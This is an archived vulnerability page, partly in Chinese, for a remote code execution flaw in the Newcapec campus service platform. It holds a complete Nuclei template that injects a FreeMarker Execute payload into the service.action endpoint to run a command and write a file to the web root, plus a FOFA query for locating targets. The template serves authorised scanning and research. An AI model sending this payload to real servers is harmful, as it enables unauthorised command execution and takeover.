---
title: 'newcapec-rce: Newcapec - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Newcapec
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/newcapec-rce.yaml
biupoc_url: https://poc.biu.life/ti/YApF6meHvrSecSy6ExbEuYnYSBGqUL1y1erS7S3QJ-H_TYTaNI0F89ACwewfncco46MBTM4AQwDJhkwq0QHEMw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/newcapec-rce.yaml
- https://github.com/hanc00l/some_nuclei_templates/blob/main/NewCapec-rce-service.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
---

# newcapec-rce: Newcapec - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YApF6meHvrSecSy6ExbEuYnYSBGqUL1y1erS7S3QJ-H_TYTaNI0F89ACwewfncco46MBTM4AQwDJhkwq0QHEMw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Newcapec
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Newcapec front-end service management platform service.action interface has a remote command execution vulnerability, attackers can use the vulnerability to obtain server permissions.

## PoC

```yaml
id: newcapec-rce

info:
  name: Newcapec - Remote Code Execution
  author: ritikchaddha
  severity: critical
  description: |
    Newcapec front-end service management platform service.action interface has a remote command execution vulnerability, attackers can use the vulnerability to obtain server permissions.
  reference:
    - https://forum.butian.net/article/242
  metadata:
    max-request: 2
    fofa-query: title="掌上校园服务管理平台"
  tags: newcapec,rce,intrusive,vuln

variables:
  file: "{{rand_base(5)}}"
  data: "{{randstr}}"

http:
  - raw:
      - |
        @timeout: 30s
        POST /service_transport/service.action HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"command":"GetFZinfo","UnitCode":"<#assign ex = \"freemarker.template.utility.Execute\"?new()>${ex(\"cmd /c echo {{data}} > ./webapps/ROOT/{{file}}.txt\")}"}

      - |
        GET /{{file}}.txt HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200 && status_code_2 == 200'
          - 'contains(header_1, "text/plain") && contains(header_2, "text/plain")'
          - 'contains(body_1, "{\"_result\":")'
          - 'contains(body_2, "{{data}}")'
        condition: and
# digest: 4b0a00483046022100ee87d2a68cd5a9a6b5fa0139e2a35606c7fcba93b8224745c4ad5f6fdcc8c0ff022100aba5ec819e86125b59b7399cf4dd55457046234a0cf5464b287bfaa617a04ab1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_newcapec-rce-newcapec-remote-code-execution.yaml`](../../pocs/2025/2025_newcapec-rce-newcapec-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/newcapec-rce.yaml
- https://github.com/hanc00l/some_nuclei_templates/blob/main/NewCapec-rce-service.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
